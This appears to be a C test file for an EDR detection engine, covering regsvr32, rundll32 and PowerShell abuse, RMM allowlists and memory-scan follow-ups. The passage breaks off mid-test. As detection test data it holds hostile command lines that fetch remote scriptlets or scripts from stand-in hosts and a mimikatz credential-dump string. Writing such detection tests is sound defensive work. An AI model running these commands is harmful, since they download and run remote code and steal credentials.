#include "edr/detection_decision.h"
#include "edr/detection_profile.h"
#include "edr/policy_v2.h"
#include "cJSON.h"

#include <assert.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static void init(EdrBehaviorRecord *r) {
  memset(r, 0, sizeof(*r));
  r->type = EDR_EVENT_PROCESS_CREATE;
  r->priority = 1u;
}

static void test_setenv(const char *k, const char *v) {
#ifdef _WIN32
  _putenv_s(k, v);
#else
  setenv(k, v, 1);
#endif
}

static void test_unsetenv(const char *k) {
#ifdef _WIN32
  _putenv_s(k, "");
#else
  unsetenv(k);
#endif
}

static cJSON *parse_context(const EdrBehaviorRecord *r) {
  cJSON *root = cJSON_ParseWithOpts(r->detection_context, NULL, 1);
  assert(root != NULL);
  assert(cJSON_IsObject(root));
  return root;
}

static cJSON *context_object(cJSON *root, const char *parent, const char *child) {
  cJSON *value = cJSON_GetObjectItemCaseSensitive(root, parent);
  assert(cJSON_IsObject(value));
  if (!child) return value;
  value = cJSON_GetObjectItemCaseSensitive(value, child);
  assert(cJSON_IsObject(value));
  return value;
}

static int omission_has(const cJSON *root, const char *field, const char *source,
                        const char *reason) {
  const cJSON *source_map = cJSON_GetObjectItemCaseSensitive(root, "omission_sources");
  const cJSON *sources = cJSON_GetObjectItemCaseSensitive(source_map, field);
  const cJSON *item;
  int source_found = 0;
  cJSON_ArrayForEach(item, sources) {
    if (cJSON_IsString(item) && strcmp(item->valuestring, source) == 0) {
      source_found = 1;
      break;
    }
  }
  if (!source_found) return 0;
  if (strcmp(reason, "invalid_utf8") == 0) {
    const cJSON *invalid = cJSON_GetObjectItemCaseSensitive(root, "invalid_fields");
    cJSON_ArrayForEach(item, invalid) {
      if (cJSON_IsString(item) && strcmp(item->valuestring, field) == 0) return 1;
    }
    return 0;
  }
  return cJSON_IsTrue(cJSON_GetObjectItemCaseSensitive(root, "projection_limited"));
}

static int omission_source_present(const cJSON *root, const char *source) {
  const cJSON *source_map = cJSON_GetObjectItemCaseSensitive(root, "omission_sources");
  const cJSON *sources;
  cJSON_ArrayForEach(sources, source_map) {
    const cJSON *item;
    cJSON_ArrayForEach(item, sources) {
      if (cJSON_IsString(item) && strcmp(item->valuestring, source) == 0) return 1;
    }
  }
  return 0;
}

static void fill_ascii(char *dst, size_t capacity, char value, size_t length) {
  assert(length < capacity);
  memset(dst, value, length);
  dst[length] = '\0';
}

static void test_regsvr32_remote_combo_high(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  snprintf(r.process_name, sizeof(r.process_name), "%s", "regsvr32.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s", "C:\\Windows\\System32\\regsvr32.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s", "regsvr32.exe /s /n /u /i:https://evil.example/a.sct scrobj.dll");
  snprintf(r.parent_name, sizeof(r.parent_name), "%s", "explorer.exe");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.drop);
  assert(!d.suppress);
  assert(d.confidence >= 0.70f);
  assert(strstr(r.detection_context, "\"remote\":true") != NULL);
  assert(strstr(r.detection_context, "\"signed\":null") != NULL);
  assert(strstr(r.detection_context, "\"signature_trust\"") != NULL);
  assert(strstr(r.detection_context, "\"detection_profile\"") != NULL);
  assert(strstr(r.detection_context, "\"detection_trigger\"") != NULL);
  assert(strstr(r.detection_context, "\"recommended_forensics\"") != NULL);
  assert(d.trigger_pmfe_scan);
  assert(!d.trigger_single_process_minidump);
  assert(strstr(r.detection_context, "\"pmfe_scan\"") != NULL);
  assert(strstr(r.detection_context, "stream_forensic_combo") != NULL);
}

static void test_regsvr32_without_combo_suppressed(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  snprintf(r.process_name, sizeof(r.process_name), "%s", "regsvr32.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s", "C:\\Windows\\System32\\regsvr32.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s", "regsvr32.exe normal.dll");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.suppress);
  assert(d.confidence <= 0.32f);
  assert(strstr(d.reason, "lolbin_without_combo_condition") != NULL);
  assert(strstr(r.detection_context, "\"suppression\"") != NULL);
  assert(strstr(r.detection_context, "\"confidence_before\"") != NULL);
}

static void test_management_tool_in_enterprise_path_downgrades(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  snprintf(r.process_name, sizeof(r.process_name), "%s", "TeamViewer.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s", "C:\\Program Files\\TeamViewer\\TeamViewer.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s", "TeamViewer.exe --service");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.suppress);
  assert(d.confidence < 0.25f);
  assert(d.drop);
}

static void test_shellcode_recommends_minidump_and_pmfe(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_PROTOCOL_SHELLCODE;
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s", "detector=yara rule=EternalBlue score=1.0 proto=smb2");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.drop);
  assert(d.trigger_pmfe_scan);
  assert(!d.trigger_single_process_minidump);
  assert(strstr(r.detection_context, "\"engine\":\"shellcode\"") != NULL);
  assert(strstr(r.detection_context, "\"engine_evidence\"") != NULL);
  assert(strstr(r.detection_context, "\"schema\":\"shellcode_result_v1\"") != NULL);
  assert(strstr(r.detection_context, "\"flow\"") != NULL);
  assert(strstr(r.detection_context, "\"detector\":\"yara\"") != NULL);
  assert(strstr(r.detection_context, "\"rule\":\"EternalBlue\"") != NULL);
  assert(strstr(r.detection_context, "\"proto\":\"smb2\"") != NULL);
  assert(strstr(r.detection_context, "shellcode_high_signal") != NULL);
}

static void test_webshell_triggers_targeted_pmfe(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_WEBSHELL_DETECTED;
  snprintf(r.file_path, sizeof(r.file_path), "%s", "/var/www/html/upload/shell.php");
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "detector=yara rule=PHP_Webshell_Eval score=0.91 proto=http mitre=T1505.003");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.drop);
  assert(d.trigger_pmfe_scan);
  assert(strstr(r.detection_context, "\"engine\":\"webshell\"") != NULL);
  assert(strstr(r.detection_context, "\"schema\":\"webshell_result_v1\"") != NULL);
  assert(strstr(r.detection_context, "\"webshell_files\"") != NULL);
  assert(strstr(r.detection_context, "\"targeted_files\":true") != NULL);
  assert(strstr(r.detection_context, "\"rule\":\"PHP_Webshell_Eval\"") != NULL);
  assert(strstr(r.detection_context, "webshell_high_signal") != NULL);
}

static void test_pmfe_result_keeps_memory_evidence(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_PMFE_SCAN_RESULT;
  snprintf(r.pmfe_snapshot, sizeof(r.pmfe_snapshot), "%s", "{\"ave\":0.77,\"mz\":1,\"stomp\":0}");
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s", "detector=pmfe score=0.77 mitre=T1055");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.drop);
  assert(!d.trigger_pmfe_scan);
  assert(strstr(r.detection_context, "\"engine\":\"pmfe\"") != NULL);
  assert(strstr(r.detection_context, "\"schema\":\"pmfe_result_v1\"") != NULL);
  assert(strstr(r.detection_context, "\"pmfe_snapshot\"") != NULL);
  assert(strstr(r.detection_context, "\"detector\":\"pmfe\"") != NULL);
  assert(strstr(r.detection_context, "pmfe_result_feedback") != NULL);
}

static void test_pmfe_clean_shellcode_followup_closes_without_alert(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_PMFE_SCAN_RESULT;
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "detector=pmfe followup_only=1 source_alert_id=sc-123 "
           "pmfe_status=completed_clean pmfe_verdict=clean score=0.05 mitre=-");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s",
           "regions=7 private_exec=0 stomp_suspicious=0 mz_hits=0 ave_max_score=0");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.suppress);
  assert(!d.drop);
  assert(d.confidence < 0.25f);
  assert(strcmp(d.selection_action, "emit_context") == 0);
  assert(strstr(d.reason, "pmfe_followup_clean") != NULL);
  assert(strstr(r.detection_context, "\"source_alert_id\":\"sc-123\"") != NULL);
  assert(strstr(r.detection_context, "\"followup_only\":true") != NULL);
  assert(strstr(r.detection_context, "\"status\":\"completed_clean\"") != NULL);
  assert(strstr(r.detection_context, "\"verdict\":\"clean\"") != NULL);
}

static void test_pmfe_failed_shellcode_followup_reports_context(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_PMFE_SCAN_RESULT;
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "detector=pmfe followup_only=1 source_alert_id=sc-789 "
           "pmfe_status=failed pmfe_verdict=inconclusive score=0.35 mitre=-");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.suppress);
  assert(!d.drop);
  assert(d.confidence < 0.25f);
  assert(strcmp(d.selection_action, "emit_context") == 0);
  assert(strstr(d.reason, "pmfe_followup_inconclusive") != NULL);
  assert(strstr(r.detection_context, "\"source_alert_id\":\"sc-789\"") != NULL);
  assert(strstr(r.detection_context, "\"status\":\"failed\"") != NULL);
  assert(strstr(r.detection_context, "\"verdict\":\"inconclusive\"") != NULL);
}

static void test_pmfe_suspicious_shellcode_followup_keeps_alert(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_PMFE_SCAN_RESULT;
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "detector=pmfe followup_only=1 source_alert_id=sc-456 "
           "pmfe_status=completed_suspicious pmfe_verdict=suspicious score=0.94 mitre=T1055");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s",
           "regions=9 private_exec=1 stomp_suspicious=1 mz_hits=1 ave_max_score=0.94");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.suppress);
  assert(!d.drop);
  assert(d.confidence >= 0.70f);
  assert(strstr(r.detection_context, "\"source_alert_id\":\"sc-456\"") != NULL);
  assert(strstr(r.detection_context, "\"status\":\"completed_suspicious\"") != NULL);
  assert(strstr(r.detection_context, "\"verdict\":\"suspicious\"") != NULL);
}

static void test_rmm_enterprise_allowlist_policy_suppresses_remote_noise(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  test_setenv("EDR_DETECTION_RMM_ALLOWLIST", "ScreenConnect.ClientService.exe,C:\\Program Files\\ScreenConnect\\");
  test_setenv("EDR_DETECTION_RMM_POLICY_VERSION", "tenant-demo-rmm-v1");
  test_setenv("EDR_DETECTION_RMM_ROLLBACK_VERSION", "tenant-demo-rmm-v0");
  snprintf(r.process_name, sizeof(r.process_name), "%s", "ScreenConnect.ClientService.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s", "C:\\Program Files\\ScreenConnect\\ClientService.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s", "ScreenConnect.ClientService.exe --service");
  snprintf(r.net_dst, sizeof(r.net_dst), "%s", "198.51.100.9");
  r.net_dport = 443u;
  edr_detection_decision_evaluate(&r, &d);
  assert(d.suppress);
  assert(strstr(d.reason, "rmm_enterprise_allowlist_policy") != NULL);
  assert(strstr(r.detection_context, "\"rmm_policy_match\":true") != NULL);
  assert(strstr(r.detection_context, "\"suppression\"") != NULL);
  assert(strstr(r.detection_context, "\"reason\":\"rmm_enterprise_allowlist_policy\"") != NULL);
  assert(strstr(r.detection_context, "\"confidence_after\"") != NULL);
  assert(strstr(r.detection_context, "tenant-demo-rmm-v1") != NULL);
  assert(strstr(r.detection_context, "\"hit_count\":") != NULL);
  assert(strstr(r.detection_context, "\"rollback_available\":true") != NULL);
  assert(strstr(r.detection_context, "tenant-demo-rmm-v0") != NULL);
  test_unsetenv("EDR_DETECTION_RMM_ALLOWLIST");
  test_unsetenv("EDR_DETECTION_RMM_POLICY_VERSION");
  test_unsetenv("EDR_DETECTION_RMM_ROLLBACK_VERSION");
}

static void test_process_context_window_correlates_remote_script(void) {
  EdrBehaviorRecord r1;
  EdrBehaviorRecord r2;
  EdrDetectionDecision d;
  init(&r1);
  r1.type = EDR_EVENT_NET_CONNECT;
  r1.pid = 9901u;
  r1.process_start_key = 0x9901u;
  r1.process_creation_filetime_100ns = 133801632000099010ULL;
  r1.event_time_ns = 1779338600000000000LL;
  snprintf(r1.process_name, sizeof(r1.process_name), "%s", "powershell.exe");
  snprintf(r1.net_dst, sizeof(r1.net_dst), "%s", "203.0.113.77");
  r1.net_dport = 443u;
  edr_detection_decision_evaluate(&r1, &d);

  init(&r2);
  r2.type = EDR_EVENT_SCRIPT_POWERSHELL;
  r2.pid = 9901u;
  r2.process_start_key = r1.process_start_key;
  r2.process_creation_filetime_100ns = r1.process_creation_filetime_100ns;
  r2.event_time_ns = 1779338605000000000LL;
  snprintf(r2.process_name, sizeof(r2.process_name), "%s", "powershell.exe");
  snprintf(r2.cmdline, sizeof(r2.cmdline), "%s", "powershell.exe -nop -enc SQBFAFgA");
  snprintf(r2.script_snippet, sizeof(r2.script_snippet), "%s",
           "sensor=scriptblock script_content=IEX_DownloadString");
  edr_detection_decision_evaluate(&r2, &d);
  assert(!d.drop);
  assert(d.context_correlated);
  assert(d.confidence >= 0.70f);
  assert(d.trigger_pmfe_scan);
  assert(strstr(d.reason, "process_window_remote_script") != NULL);
  assert(strstr(r2.detection_context, "\"process_context\":true") != NULL);
}

static void test_pid_only_parent_context_does_not_cross_generations(void) {
  EdrBehaviorRecord parent;
  EdrBehaviorRecord child;
  EdrDetectionDecision d;
  init(&parent);
  parent.type = EDR_EVENT_SCRIPT_POWERSHELL;
  parent.pid = 9902u;
  parent.process_start_key = 0x9902u;
  parent.process_creation_filetime_100ns = 133801632000099020ULL;
  parent.event_time_ns = 1779338610000000000LL;
  snprintf(parent.process_name, sizeof(parent.process_name), "%s", "powershell.exe");
  snprintf(parent.cmdline, sizeof(parent.cmdline), "%s", "powershell.exe -nop IEX DownloadString('https://evil/a.ps1')");
  snprintf(parent.script_snippet, sizeof(parent.script_snippet), "%s", "sensor=scriptblock script_content=IEX_DownloadString");
  edr_detection_decision_evaluate(&parent, &d);

  init(&child);
  child.type = EDR_EVENT_PROCESS_CREATE;
  child.pid = 9903u;
  child.ppid = 9902u;
  child.process_start_key = 0x9903u;
  child.process_creation_filetime_100ns = 133801632000099030ULL;
  child.event_time_ns = 1779338615000000000LL;
  snprintf(child.process_name, sizeof(child.process_name), "%s", "regsvr32.exe");
  snprintf(child.exe_path, sizeof(child.exe_path), "%s", "C:\\Windows\\System32\\regsvr32.exe");
  snprintf(child.cmdline, sizeof(child.cmdline), "%s", "regsvr32.exe normal.dll");
  edr_detection_decision_evaluate(&child, &d);
  assert(!d.drop);
  assert(d.suppress);
  assert(!d.context_correlated);
  assert(strstr(d.reason, "process_tree_parent_remote_script") == NULL);
  assert(strstr(child.detection_context, "\"process_context\":false") != NULL);
}

static void test_file_policy_allowlist_suppresses_known_rmm(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  const char *path = "edr_detection_rmm_allowlist.txt";
  FILE *f = fopen(path, "wb");
  assert(f != NULL);
  fputs("ScreenConnect.ClientService.exe\nC:\\Program Files\\ScreenConnect\\\n", f);
  fclose(f);
  test_setenv("EDR_DETECTION_RMM_ALLOWLIST_FILE", path);
  test_setenv("EDR_DETECTION_RMM_POLICY_VERSION", "tenant-demo-rmm-file-v1");
  init(&r);
  snprintf(r.process_name, sizeof(r.process_name), "%s", "ScreenConnect.ClientService.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s", "C:\\Program Files\\ScreenConnect\\ClientService.exe");
  snprintf(r.net_dst, sizeof(r.net_dst), "%s", "198.51.100.9");
  r.net_dport = 443u;
  edr_detection_decision_evaluate(&r, &d);
  assert(d.suppress);
  assert(strstr(d.reason, "rmm_enterprise_allowlist_policy") != NULL);
  assert(strstr(r.detection_context, "\"suppression\"") != NULL);
  assert(strstr(r.detection_context, "tenant-demo-rmm-file-v1") != NULL);
  test_unsetenv("EDR_DETECTION_RMM_ALLOWLIST_FILE");
  test_unsetenv("EDR_DETECTION_RMM_POLICY_VERSION");
  remove(path);
}

static void test_false_positive_feedback_policy_suppresses_known_tool(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  test_setenv("EDR_DETECTION_FP_FEEDBACK", "AcmeBackup.exe,C:\\Program Files\\AcmeBackup\\");
  test_setenv("EDR_DETECTION_FP_POLICY_VERSION", "tenant-fp-v3");
  test_setenv("EDR_DETECTION_FP_ROLLBACK_VERSION", "tenant-fp-v2");
  snprintf(r.process_name, sizeof(r.process_name), "%s", "AcmeBackup.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s", "C:\\Program Files\\AcmeBackup\\AcmeBackup.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s", "AcmeBackup.exe --sync");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.suppress);
  assert(d.drop);
  assert(strstr(d.reason, "false_positive_feedback_policy") != NULL);
  assert(strstr(r.detection_context, "\"false_positive_feedback\":true") != NULL);
  assert(strstr(r.detection_context, "\"reason\":\"false_positive_feedback_policy\"") != NULL);
  assert(strstr(r.detection_context, "tenant-fp-v3") != NULL);
  assert(strstr(r.detection_context, "tenant-fp-v2") != NULL);
  assert(strstr(r.detection_context, "\"hit_count\":") != NULL);
  test_unsetenv("EDR_DETECTION_FP_FEEDBACK");
  test_unsetenv("EDR_DETECTION_FP_POLICY_VERSION");
  test_unsetenv("EDR_DETECTION_FP_ROLLBACK_VERSION");
}

static void test_event_quality_high_signal_emits_alert(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_PROTOCOL_SHELLCODE;
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "detector=yara rule=CobaltStrike score=0.96 proto=http");
  snprintf(r.net_dst, sizeof(r.net_dst), "%s", "203.0.113.50");
  r.net_dport = 443u;
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.drop);
  assert(!d.suppress);
  assert(d.event_quality_score >= 80u);
  assert(strcmp(d.selection_action, "emit_alert") == 0);
  assert(strstr(d.signal_reasons, "shellcode_signal") != NULL);
  assert(d.noise_reasons[0] == '\0');
  assert(strstr(r.detection_context, "\"event_quality\"") != NULL);
  assert(strstr(r.detection_context, "\"selection_action\":\"emit_alert\"") != NULL);
  assert(strstr(r.detection_context, "\"signal_reasons\":[") != NULL);
}

static void test_event_quality_fp_feedback_downgrades(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  test_setenv("EDR_DETECTION_FP_FEEDBACK", "FDSensorTaskLaunch.ps1,C:\\Program Files\\FDSecurity\\");
  snprintf(r.process_name, sizeof(r.process_name), "%s", "powershell.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s",
           "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\\Program Files\\FDSecurity\\FDSensorTaskLaunch.ps1");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.suppress);
  assert(strstr(d.noise_reasons, "false_positive_feedback_policy") != NULL);
  assert(d.suppression_score > 0u);
  /* suppress 时不应是 emit_alert；低分应落入 local_only / drop。 */
  assert(strcmp(d.selection_action, "emit_alert") != 0);
  assert(strstr(r.detection_context, "\"noise_reasons\":[") != NULL);
  assert(strstr(r.detection_context, "false_positive_feedback_policy") != NULL);
  test_unsetenv("EDR_DETECTION_FP_FEEDBACK");
}

static void test_event_quality_detected_shellcode_alert(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.priority = 0u; /* P0 */
  r.type = EDR_EVENT_PROTOCOL_SHELLCODE;
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s", "detector=yara rule=EternalBlue score=1.0 proto=smb2");
  edr_detection_decision_evaluate(&r, &d);
  assert(!d.drop);
  assert(strcmp(d.selection_action, "emit_alert") == 0);
}

static void test_event_quality_suppressed_p0_retains_score(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.priority = 0u;
  test_setenv("EDR_DETECTION_FP_FEEDBACK",
              "FDSensorTaskLaunch.ps1,C:\\Program Files\\FDSecurity\\");
  snprintf(r.process_name, sizeof(r.process_name), "%s", "powershell.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s",
           "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s",
           "powershell.exe -File C:\\Program Files\\FDSecurity\\FDSensorTaskLaunch.ps1");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.suppress);
  assert(!d.drop);
  assert(d.event_quality_score == 10u);
  assert(strcmp(d.selection_action, "drop") == 0);
  test_unsetenv("EDR_DETECTION_FP_FEEDBACK");
}

static void test_conditional_suppression_downgrades_matching_variant(void) {
  /* 紧凑串：target \037 process \037 action \037 reason \037 contains_all(\035)。
   * 用八进制转义避免 \x 贪婪吞掉后续十六进制字母。 */
  const char *rules =
      "agent_decision_v1\037rundll32.exe\037downgrade\037auto_fp_R-LOLBIN-002\037"
      "davclnt.dll,DavSetCookie\035localhost";
  test_setenv("EDR_DETECTION_SUPPRESSION_RULES", rules);

  /* 命中条件（rundll32 + davclnt + localhost）→ 降级。 */
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  snprintf(r.process_name, sizeof(r.process_name), "%s", "rundll32.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s", "C:\\Windows\\System32\\rundll32.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s",
           "rundll32.exe C:\\WINDOWS\\system32\\davclnt.dll,DavSetCookie localhost@9843 http://localhost:9843/desktop.ini");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.suppress);
  assert(strstr(d.reason, "conditional_suppression") != NULL);
  assert(strstr(d.noise_reasons, "conditional_suppression") != NULL);

  /* 同进程但外链（非 localhost）→ 不命中条件 → 保留告警能力。 */
  EdrBehaviorRecord r2;
  EdrDetectionDecision d2;
  init(&r2);
  snprintf(r2.process_name, sizeof(r2.process_name), "%s", "rundll32.exe");
  snprintf(r2.exe_path, sizeof(r2.exe_path), "%s", "C:\\Windows\\System32\\rundll32.exe");
  snprintf(r2.cmdline, sizeof(r2.cmdline), "%s",
           "rundll32.exe davclnt.dll,DavSetCookie http://evil.example/payload.sct");
  edr_detection_decision_evaluate(&r2, &d2);
  assert(strstr(d2.reason, "conditional_suppression") == NULL);

  test_unsetenv("EDR_DETECTION_SUPPRESSION_RULES");
}

static void test_conditional_suppression_skips_high_signal(void) {
  const char *rules = "agent_decision_v1\037powershell.exe\037drop\037r\037encodedcommand";
  test_setenv("EDR_DETECTION_SUPPRESSION_RULES", rules);
  /* 凭据转储等高危信号不应被条件化 suppression 误降级。 */
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  snprintf(r.process_name, sizeof(r.process_name), "%s", "powershell.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s",
           "powershell.exe -EncodedCommand SQBFAFgA ; lsass mimikatz sekurlsa::logonpasswords");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "conditional_suppression") == NULL);
  test_unsetenv("EDR_DETECTION_SUPPRESSION_RULES");
}

static void test_conditional_suppression_preserves_scope_and_counterexamples(void) {
  const char *rules = "agent_decision_v1\037reader.exe\037downgrade\037safe_variant\037allowed.ps1\037forbidden\035remote.example";
  test_setenv("EDR_DETECTION_SUPPRESSION_RULES", rules);
  const char *names[] = {"READER.EXE", "reader.exe", "reader.exe", "other.exe", "", "evilreader.exe"};
  const char *commands[] = {"reader.exe allowed.ps1", "reader.exe allowed.ps1 forbidden",
                          "reader.exe allowed.ps1 remote.example", "reader.exe allowed.ps1",
                          "reader.exe allowed.ps1", "reader.exe allowed.ps1"};
  for (size_t i = 0; i < sizeof(names)/sizeof(names[0]); i++) {
    EdrBehaviorRecord r;
    EdrDetectionDecision d;
    init(&r);
    snprintf(r.source_completeness, sizeof(r.source_completeness), "%s", "COMPLETE");
    snprintf(r.process_name, sizeof(r.process_name), "%s", names[i]);
    snprintf(r.cmdline, sizeof(r.cmdline), "%s", commands[i]);
    edr_detection_decision_evaluate(&r, &d);
    assert((strstr(d.reason, "conditional_suppression") != NULL) == (i == 0));
  }
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  snprintf(r.process_name, sizeof(r.process_name), "%s", "reader.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s", "reader.exe allowed.ps1");
  snprintf(r.detection_context, sizeof(r.detection_context), "%s", "{\"rule_id\":\"R-CRED-003\"}");
  test_setenv("EDR_DETECTION_SUPPRESSION_RULES", "R-CRED-003\037reader.exe\037downgrade\037scoped\037allowed.ps1");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "conditional_suppression") == NULL);
  /* Explicitly unscoped rules retain their process and token constraints. */
  test_setenv("EDR_DETECTION_SUPPRESSION_RULES", "\037reader.exe\037downgrade\037unscoped\037allowed.ps1");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "conditional_suppression") != NULL);
  test_unsetenv("EDR_DETECTION_SUPPRESSION_RULES");
}

static void test_conditional_suppression_requires_complete_counterexample_text(void) {
  static const char *truncated[] = {
    "source.cmdline", "source.cmdline_quality_unknown", "source.file_path",
    "source.exe_path", "source.script_snippet", "source.process_name",
    "source.parent_name", "source.parent_path", "source.parent_cmdline",
    "source.net_dst", "source.dns_query", "source.reg_key_path",
    "source.username", "source.file_old_path", "source.network_aux_path",
    "source.reg_value_name", "source.reg_value_data",
    "source.list_overflow", "source.source_completeness"
  };
  const char *rules = "agent_decision_v1\037reader.exe\037downgrade\037safe_variant\037allowed.ps1\037forbidden";
  test_setenv("EDR_DETECTION_SUPPRESSION_RULES", rules);
  for (size_t i = 0; i < sizeof(truncated) / sizeof(truncated[0]); i++) {
    EdrBehaviorRecord r;
    EdrDetectionDecision d;
    init(&r);
    snprintf(r.source_completeness, sizeof(r.source_completeness), "%s", "COMPLETE");
    snprintf(r.process_name, sizeof(r.process_name), "%s", "reader.exe");
    snprintf(r.cmdline, sizeof(r.cmdline), "%s", "reader.exe allowed.ps1");
    edr_behavior_mark_source_truncated(&r, truncated[i]);
    edr_detection_decision_evaluate(&r, &d);
    assert(strstr(d.reason, "conditional_suppression") == NULL);
  }
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  snprintf(r.source_completeness, sizeof(r.source_completeness), "%s", "COMPLETE");
  snprintf(r.process_name, sizeof(r.process_name), "%s", "reader.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s", "reader.exe allowed.ps1");
  snprintf(r.parent_path, sizeof(r.parent_path), "%s", "C:\\forbidden\\parent.exe");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "conditional_suppression") == NULL);
  init(&r);
  snprintf(r.process_name, sizeof(r.process_name), "%s", "reader.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s", "reader.exe allowed.ps1");
  /* Missing or unrecognized provenance cannot prove a token is absent. */
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "conditional_suppression") == NULL);
  snprintf(r.source_completeness, sizeof(r.source_completeness), "%s", "UNKNOWN");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "conditional_suppression") == NULL);

  /* The original command contains the counterexample beyond the local cap. */
  size_t cap = sizeof(r.cmdline);
  char *original = (char *)malloc(cap + 32u);
  assert(original != NULL);
  memset(original, 'x', cap + 31u);
  memcpy(original, "reader.exe allowed.ps1 ", sizeof("reader.exe allowed.ps1 ") - 1u);
  memcpy(original + cap + 1u, " forbidden", sizeof(" forbidden"));
  snprintf(r.cmdline, cap, "%s", original);
  free(original);
  assert(strstr(r.cmdline, "forbidden") == NULL);
  edr_behavior_mark_source_truncated(&r, "source.cmdline");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "conditional_suppression") == NULL);

  /* A clipped name cannot authorize even a rule without counterexamples. */
  init(&r);
  snprintf(r.process_name, sizeof(r.process_name), "%s", "reader.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s", "reader.exe allowed.ps1");
  edr_behavior_mark_source_truncated(&r, "source.process_name");
  test_setenv("EDR_DETECTION_SUPPRESSION_RULES", "agent_decision_v1\037reader.exe\037downgrade\037name\037allowed.ps1");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "conditional_suppression") == NULL);
  test_unsetenv("EDR_DETECTION_SUPPRESSION_RULES");
}

static void test_powershell_passthru_not_webshell_and_php_kept(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  init(&r);
  r.type = EDR_EVENT_SCRIPT_POWERSHELL;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "powershell.exe");
  snprintf(r.exe_path, sizeof(r.exe_path), "%s",
           "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "%s",
           "powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass "
